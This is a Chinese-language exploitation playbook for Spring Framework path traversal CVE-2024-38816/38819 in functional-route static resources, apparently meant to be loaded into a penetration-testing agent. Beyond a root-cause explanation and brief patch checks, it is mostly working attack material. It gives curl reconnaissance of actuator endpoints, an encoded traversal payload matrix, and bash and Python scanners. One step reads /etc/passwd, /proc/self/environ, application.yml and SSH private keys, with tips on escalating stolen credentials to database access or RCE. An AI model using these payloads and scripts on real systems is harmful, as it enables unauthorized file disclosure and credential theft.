---
title: CVE-2024-38816/38819：Spring 函数式 Web 框架与静态资源路径穿越
categories: ["web"]
topics: ["CVE-2024-38816", "CVE-2024-38819", "RouterFunctions 路径穿越", "PathPattern 归一化"]
signals: ["RouterFunctions.resources", "FileSystemResource", "PathResource", "..%2f", "6.1.13"]
load_when: 目标 Spring 应用使用 RouterFunctions/WebMvc.fn 提供文件下载或静态资源，且 spring-webmvc 低于 6.1.14/6.0.25/5.3.41 时加载
---

# CVE-2024-38816/38819：Spring 函数式 Web 框架与静态资源路径穿越

> **适用版本**：Spring Framework 5.3.0–5.3.40、6.0.0–6.0.24、6.1.0–6.1.13（CVE-2024-38816 的修复线为 5.3.40/6.0.24/6.1.13，CVE-2024-38819 为同批后续绕过，修复线 5.3.41/6.0.25/6.1.14）。对应 Spring Boot 2.7.x / 3.0–3.1.x / 3.2–3.3.x，映射关系需核实。
> **最后更新**：2026-12-06
> **覆盖**：函数式端点 `RouterFunctions.resources(...)` 配合 `FileSystemResource`/`PathResource` 的路径穿越；`PathPattern` 与 `AntPathMatcher` 的解码与归一化差异；`..%2f` 等编码矩阵；检测、利用与补丁验证。
> **参考**：见文末「参考来源」。

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：应用使用函数式路由（WebMvc.fn/WebFlux.fn）暴露文件下载，例如 `/files/**`、`/static/**`、`/download/**` 直接返回文件内容；第二信号：`spring-webmvc` 版本落在受影响区间；第三信号：对同一路径带 `..` 的请求返回内容而非 400。

```bash
T=10.0.0.5
# 1) 版本线索：错误页栈、actuator、静态资源指纹
curl -s http://$T/actuator/env | jq -r '..|strings' | grep -iE 'spring-webmvc|spring-boot' | head
curl -s http://$T/actuator/info | head -c 400; echo
# 2) 是否使用函数式路由：mappings 端点会列出 RouterFunctionMapping 与 pattern
curl -s http://$T/actuator/mappings | jq -r '.contexts[].mappings.dispatcherServlets[].details' 2>/dev/null | grep -i 'RouterFunction' | head
# 3) 找静态资源/下载入口（对比 200 与 404 的行为差异）
for p in /files/ /static/ /download/ /assets/ /public/; do
  curl -s -o /dev/null -w "$p %{http_code} %{size_download}\n" "http://$T$p"
done
# 4) 最小穿越探测（必须 --path-as-is，否则 curl 会先归一化 ..）
curl -s --path-as-is -o /tmp/t -w '%{http_code} %{size_download}\n' \
  "http://$T/files/..%2f..%2f..%2fetc%2fpasswd"; head -c 120 /tmp/t; echo
# 5) 对照：不带编码的 .. 应被容器/框架拦掉
curl -s --path-as-is -o /dev/null -w 'plain %{http_code}\n' "http://$T/files/../../../etc/passwd"
```

| 现象 | 推断 |
|---|---|
| 下载路由返回 `Content-Disposition: attachment` 且由框架直接吐字节 | 高概率是 `FileSystemResource`/`PathResource` 直读 |
| `/actuator/mappings` 出现 `RouterFunctionMapping` | 使用函数式端点，命中 CVE 的前提之一 |
| `..%2f` 请求返回 200 且内容为 `/etc/passwd` | 已可利用（400/404 才说明被拦） |
| 所有 `..` 变体统一 400 | 容器拒绝编码斜杠，换 `%2e%2e/` 或换容器再试 |
| 版本 6.1.13/6.0.24/5.3.40 | 38816 已修，但 38819 仍未修，继续试绕过 |
| 版本 ≥6.1.14/6.0.25/5.3.41 | 两条都已修，转查其他入口（自定义 Controller + FileSystemResource 也可能有同类问题） |

## 核心知识点

### 1. 漏洞面：函数式路由直读文件系统

- 触发代码形态只有两种，识别时按此对照：

```java
// 形态 A：直接把目录挂成路由
@Bean
RouterFunction<ServerResponse> files() {
    return RouterFunctions.resources("/files/**", new FileSystemResource("/data/files/"));
}

// 形态 B：自己拼 Resource
RouterFunctions.route().GET("/dl/{name}", req ->
    ServerResponse.ok().body(new FileSystemResource(base.resolve(req.pathVariable("name")))))
        .build();
```

- 形态 A 的内部实现是 `PathResourceLookupFunction`：先用 `PathPattern` 匹配 `/files/**`，再把剩余路径交给 `location.createRelative(relativePath)`，最后 `checkResource()` 做一次前缀校验。
- 形态 B 取决于业务代码是否做了 `getCanonicalPath()` 之类校验；大多数"看起来安全"的实现只做了 `startsWith(base)`，同样是可绕的。
- 普通 MVC 的静态资源（`spring.web.resources.static-locations`）由 `ResourceHttpRequestHandler` 处理，它自带 `isInvalidPath`/`cleanPath` 校验，**不属于本 CVE 范围**；但历史上另有独立 CVE，仍建议单独测。
- `ClassPathResource` 不作为 `location` 时无法逃出 classpath，一般不可穿越（`createRelative` 仍可读到 classpath 内相邻资源）。

### 2. 根因：匹配阶段与解析阶段对"编码"的处理不一致

- `PathPattern` 匹配的是 `PathContainer`，它按 `/` 切段后对**每个段**做 percent 解码：`%2e%2e` 解成 `..`，因此 `**` 会把这个"看起来是普通段"的 `..` 一起吞下，匹配成功。
- 关键差异在于 `%2f`：`PathContainer` 是按原始 `/` 切段的，`%2f` 不会在切段时变成分隔符，所以 `..%2f..%2fetc%2fpasswd` 在匹配阶段是**一个**段；等到 `createRelative()` 拼接资源时，`FileSystemResource.createRelative()` 把字符串交给 `File`/`Path` 解析，编码被还原 → `../` 生效，逃出根目录。
- 即"匹配用解码后的段、解析用还原后的路径字符串"，两个阶段对 `..` 的语义判断不同，中间没有规范化，这是 38816 的机制主干。【已验证：与公开分析一致；具体容器行为需实测】
- 38819 是同一组件的后续绕过：38816 的修复对部分编码形态检查不完整，攻击者换编码/换段形态仍可穿越，修复版本再抬一档到 5.3.41/6.0.25/6.1.14。【需核实：具体绕过 payload 与修复 diff】

### 3. `checkResource` 前缀校验为什么失效

- 函数式资源处理器在返回前会比对资源 URL 与挂载目录 URL 的路径前缀，只有"以挂载目录开头"才放行。
- 若拼接结果保留 `..` 未归一化（`file:/data/files/../../etc/passwd`），字符串前缀检查依然以 `/data/files/` 开头 → 校验通过，真正读文件时由文件系统完成解析 → 读到目录外内容。
- 正确做法是 `getCanonicalPath()`/`toRealPath()` 后再比前缀，或直接拒绝任何含 `..`/编码分隔符的段；这也是判断目标是否"修好了"的代码级依据。

### 4. PathPattern 与 AntPathMatcher 的差异

| 维度 | AntPathMatcher（传统 MVC） | PathPattern（5.3+ 默认） |
|---|---|---|
| 匹配输入 | `UrlPathHelper` 处理后的 String 路径 | `PathContainer`（按段解析） |
| 解码时机 | 默认 `urlDecode=true`，先解码再匹配 | 每段独立解码，`%2f` 不拆段 |
| `..` 段 | 不做特殊处理，`**` 可匹配 | 同样不做特殊处理，`**` 可匹配 |
| 归一化 | 不归一化；安全性依赖处理器额外校验 | 不归一化 |
| 与静态资源的关系 | `ResourceHttpRequestHandler` 有 `isInvalidPath` | `PathResourceLookupFunction` 只有前缀校验 |

- 结论：两个匹配器本身都不做安全归一化，"是否安全"完全取决于下游处理器；函数式资源处理器恰好缺了这一步。
- 版本差异：Spring 5.3 起 MVC 默认 `PathPatternParser`；6.x 中 `AntPathMatcher` 仍用于部分兼容路径，行为差异要按实际配置确认。

### 5. 编码形态与容器行为

- Tomcat 默认拒绝 `%2f`（`ALLOW_ENCODED_SLASH=false`，返回 400），因此 `..%2f` 是否可用取决于容器配置；Jetty/Undertow/Reactor Netty 的策略各不相同。【需实测】
- `%2e%2e`（编码点）通常被容器解码为 `..`，但 Tomcat 会在路由前做点段归一化，可能把 `/files/%2e%2e/etc/passwd` 直接归一到 `/etc/passwd` 而 404；能不能打到取决于解码与归一化的先后顺序。
- 因此实战顺序是：先确认容器（响应头 `Server`、错误页模板），再按容器挑编码矩阵，而不是无脑铺全部变体。
- 反向代理层（Nginx）也会做一次 URI 归一化，`merge_slashes`、`proxy_pass` 是否带 URI 都会改变到达后端时的形态，测试时优先直连后端端口。

### 6. 影响面与"可利用"的严格前提

- 必须同时满足：使用函数式端点 + 用 `FileSystemResource`/`PathResource` 挂载 + 未在业务层做规范化校验 + 版本在受影响区间。
- 只读：穿越只能读进程可读的文件，不能直接写；但读到的 `application.yml`、`/proc/self/environ`、`.ssh/id_rsa`、数据库口令足以升级为 RCE。
- Windows 目标同样受影响，分隔符用 `..%5c` 或 `%2e%2e%5c`，目标如 `C:\Windows\win.ini`、`C:\Users\...\.ssh\id_rsa`。
- 与"下载接口 IDOR"不同，本 CVE 不依赖业务 ID，直接按路径层级穿越，因此难以通过参数白名单修补。

## 攻击链与解题流程

### Step 1 判定是否使用函数式路由

**目的**：确认命中 CVE 前提，避免在 MVC 静态资源上白费时间。
**命令**：

```bash
curl -s http://$T/actuator/mappings | jq -r '..|strings' 2>/dev/null | grep -iE 'RouterFunctionMapping|RouterFunctions' | head
# 无 actuator 时看错误页栈
curl -s "http://$T/__not_exist__" | grep -o 'org\.springframework\.web\.[a-z.]*' | sort -u | head
```

**前提**：有 actuator 或详细错误页；或能从依赖清单判断。
**失败分支**：看不到 mappings → 用行为判断：函数式端点未匹配时通常返回空 body 404，而 MVC 返回 Whitelabel JSON；再看下载响应头是否由框架直接生成。

### Step 2 定位可穿越的挂载点

**目的**：找到以文件系统目录为根的 URL 前缀。
**命令**：

```bash
for p in files static download dl assets public upload; do
  for f in index.html test.txt; do
    code=$(curl -s -o /dev/null -w '%{http_code}' "http://$T/$p/$f")
    [ "$code" != "404" ] && echo "$p/$f -> $code"
  done
done
```

**前提**：能猜到常见前缀，或前端页面里能抓到资源 URL。
**失败分支**：前缀猜不到 → 从前端 HTML/JS 里提取所有静态路径，或用 `ffuf` 跑目录字典；挂载点需要鉴权 → 先找未授权下载接口。

### Step 3 构造编码穿越

**目的**：用最少请求确认"能读到根目录外文件"。
**命令**：

```bash
P=/files
curl -s --path-as-is -D - -o /tmp/out "http://$T$P/..%2f..%2f..%2f..%2fetc%2fpasswd" | head -5
cat /tmp/out | head -3
# 若返回 400，换编码形态
for e in '..%2f' '%2e%2e%2f' '..%252f' '..%5c' '..;/' '....//'; do
  code=$(curl -s --path-as-is -o /tmp/o -w '%{http_code}' "http://$T$P/${e}${e}${e}etc%2fpasswd")
  echo "$e -> $code $(head -c 40 /tmp/o | tr -d '\n')"
done
```

**前提**：挂载点存在；容器允许相应编码。
**失败分支**：全 400 → 容器禁编码斜杠，改 `%2e%2e/` 形态或换端口/换容器；全 404 → 挂载根深度不对，调整 `../` 层数（从 3 层到 6 层逐个试）。

### Step 4 读取高价值文件

**目的**：把任意文件读转成凭据与进一步入口。
**命令**：

```bash
P=/files
for f in '..%2f..%2f..%2f..%2fetc%2fpasswd' \
         '..%2f..%2f..%2f..%2fproc%2fself%2fenviron' \
         '..%2f..%2f..%2f..%2fapp%2fconfig%2fapplication.yml' \
         '..%2f..%2f..%2f..%2froot%2f.ssh%2fid_rsa'; do
  echo "== $f"; curl -s --path-as-is "http://$T$P/$f" | head -c 300; echo
done
```

**前提**：确认可穿越；知道大致部署路径（`/app`、`/opt`、`/home`、`/srv`）。
**失败分支**：路径不对 → 先读 `/proc/self/cmdline`、`/proc/self/cwd` 定位工作目录，再读 `BOOT-INF/classes/application.yml`；权限不足 → 换进程可读的文件（`/proc/self/environ` 常含环境变量里的口令）。

### Step 5 验证补丁状态并决定后续

**目的**：区分"漏洞不存在"与"版本已修但还有别的入口"。
**命令**：

```bash
# 升级后同一 payload 应为 400/404 且无文件内容
curl -s --path-as-is -o /tmp/o -w '%{http_code}\n' "http://$T/files/..%2f..%2f..%2fetc%2fpasswd"
# 版本核实
curl -s http://$T/actuator/env | jq -r '..|strings' | grep -o 'spring-webmvc-[0-9.]*' | head -1
```

**前提**：能读到版本或行为差异。
**失败分支**：仍可读 → 属 38819 或业务自定义实现，继续试编码绕过；已修 → 转查自定义下载接口（形态 B）与 MVC 静态资源历史 CVE。

## 常见变体与绕过

- 编码矩阵：`..%2f`、`..%252f`（双编码）、`%2e%2e%2f`、`%2e%2e/`、`..%5c`（Windows）、`%c0%ae%c0%ae%2f`（overlong UTF-8，现代容器多已修）、全角句点。
- 段形态变形：`....//`（归一化后成 `../`）、`..;/`（矩阵参数）、`..%00/`、末尾加 `.` 或空格（Windows）。
- 绝对路径注入：`/files//etc/passwd`、`/files/%2fetc%2fpasswd`，部分 `createRelative` 实现会直接拼成绝对路径。
- 深度调整：从 `/files/` 出发的层数取决于挂载根的深度，脚本里应对 1–8 层做循环，而不是固定 `3` 层。
- 代理差异：Nginx `proxy_pass http://backend/;` 与不带 URI 的写法，会让 `..` 在到达后端前被归一化或原样保留，必要时直连后端端口。
- 大小写与扩展名：`/files/.%2e/`、`/files/%2E%2E/`；Windows 下大小写不敏感，`..%5c` 更稳。
- 与 38819 的关系：38816 修好后仍可能被同类编码绕过，测试版本时两条线一起跑，不要只试一种 payload 就下结论。
- 变体陷阱：`--path-as-is` 缺失时 curl 会自己把 `..` 归一化，看起来"打不通"，这是最常见的假阴性。

## 工具与脚本模板

### 依赖与版本

| 工具/库 | 版本 | 用途 |
|---|---|---|
| curl | ≥7.86 | 必须用 `--path-as-is` 保留原始路径 |
| python3 + requests | 2.31+ | 变体矩阵批量探测（requests 默认也不归一化路径） |
| ffuf | 2.1.x | 前缀/目录枚举 |
| nuclei | 3.x | 现成模板可做初筛，仍需人工确认 |
| Burp Suite | 2023+ | 手工构造编码、对比响应 |
| jq | ≥1.6 | 解析 actuator/mappings |

模板一：穿越层数 × 编码矩阵扫描

```bash
#!/usr/bin/env bash
# usage: ./cve38816.sh http://T /files
set -u
T=$1; P=${2:-/files}
ENC=('..%2f' '%2e%2e%2f' '..%252f' '..%5c' '....//' '..;/')
for e in "${ENC[@]}"; do
  for d in 2 3 4 5 6 7; do
    path=""; for ((i=0;i<d;i++)); do path+="$e"; done
    code=$(curl -s --path-as-is -o /tmp/o -w '%{http_code}' --max-time 6 \
      "$T$P/${path}etc%2fpasswd")
    len=$(wc -c </tmp/o)
    if [ "$code" = "200" ] && grep -q 'root:x:0:0' /tmp/o 2>/dev/null; then
      echo "HIT $code $len ${path}etc/passwd"; head -2 /tmp/o; exit 0
    fi
    printf '%s %-4s %s\n' "$code" "$len" "${path}etc/passwd"
  done
done
```

模板二：Python 变体探测（保留大小写与多编码组合）

```python
#!/usr/bin/env python3
import sys, requests
BASE, P = sys.argv[1], sys.argv[2]
TARGETS = ["etc/passwd", "windows/win.ini"]
SEGS = ["..%2f", "..%252f", "%2e%2e%2f", "..%5c", "....//", "..%c0%af"]
for t in TARGETS:
    for s in SEGS:
        for d in range(2, 8):
            url = f"{BASE}{P}/" + (s * d) + t.replace("/", "%2f")
            try:
                r = requests.get(url, timeout=6, verify=False)
            except Exception as e:
                continue
            if r.status_code == 200 and ("root:x:0:0" in r.text or "[fonts]" in r.text):
                print("HIT", url)
                print(r.text[:400])
                sys.exit(0)
            print(r.status_code, url)
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
|---|---|---|
| 用 curl 时不加 `--path-as-is` | 请求根本到不了后端，误判不可利用 | 抓包看实际请求行是否还含 `..` |
| 把 MVC 静态资源当目标 | `spring.web.resources` 路由上怎么试都是 400 | 看 `/actuator/mappings` 是否 `RouterFunctionMapping` |
| 层数固定写死 | 只试 3 层，全部 404 | 2–8 层循环，或先读 `/proc/self/cwd` 定位 |
| 容器禁编码斜杠 | `%2f` 一律 400 | 换 `%2e%2e/`、换端口、换容器，或走代理 |
| 版本看错 | 以为 6.1.12 就一定是漏洞，实际是 Boot 3.1（6.0.x） | 以 `spring-webmvc` 坐标版本为准，不是 Boot 版本 |
| 把 38816 与 38819 混淆 | 修到 6.1.13 仍被打穿，误判"补丁无效" | 38819 的修复线是 6.1.14/6.0.25/5.3.41 |
| 只读能力被高估 | 想直接写 webshell 失败 | 穿越是只读，写入需另找上传/日志包含 |
| 忽略代理归一化 | 本地能打通、线上不能 | 直连后端端口，对比 Nginx 与后端响应 |

## 进阶方向

- 结合 `/proc/self/environ` 与环境变量：容器化部署常把数据库口令、`SPRING_APPLICATION_JSON` 放在环境里，一次读全。
- 读 `BOOT-INF/classes/application.yml` 拿 `spring.datasource.*` 后直连数据库，或用 `jasypt` 密钥解出全部密文。
- 与 actuator 写面组合：读到 `management.endpoints.web.exposure.include` 后确认 `/env`、`/heapdump` 是否可写可读。
- 补丁审计：对比 6.1.13 与 6.1.14 的 `PathResourceLookupFunction`/`PathPattern` 变更，判断目标是否为"半修"状态。
- 同类面扩展：自定义 Controller 返回 `FileSystemResource` 时同样需要规范化校验，审查时搜 `new FileSystemResource(`、`createRelative(`。
- 防御落地：挂载点改用 `ClassPathResource`，或对 `pathWithinApplication()` 做白名单正则，禁止 `..`、`%2e`、`%2f`、`\` 出现在段内。

## 参考来源

1. NVD — CVE-2024-38816 — https://nvd.nist.gov/vuln/detail/CVE-2024-38816（访问于 2026-12-06）
2. NVD — CVE-2024-38819 — https://nvd.nist.gov/vuln/detail/CVE-2024-38819（访问于 2026-12-06）
3. Spring Security Advisory — CVE-2024-38816 — https://spring.io/security/cve-2024-38816（访问于 2026-12-06）
4. Spring Security Advisory — CVE-2024-38819 — https://spring.io/security/cve-2024-38819（访问于 2026-12-06）
5. Spring Framework — Functional Endpoints — https://docs.spring.io/spring-framework/reference/web/webmvc-functional.html（访问于 2026-12-06）
6. Spring Framework — PathPattern Javadoc — https://docs.spring.io/spring-framework/docs/current/javadoc-api/org/springframework/web/util/pattern/PathPattern.html（访问于 2026-12-06）
7. Spring Framework — AntPathMatcher Javadoc — https://docs.spring.io/spring-framework/docs/current/javadoc-api/org/springframework/util/AntPathMatcher.html（访问于 2026-12-06）
8. spring-framework v6.1.13 Release — https://github.com/spring-projects/spring-framework/releases/tag/v6.1.13（访问于 2026-12-06）
9. OWASP — Path Traversal — https://owasp.org/www-community/attacks/Path_Traversal（访问于 2026-12-06）
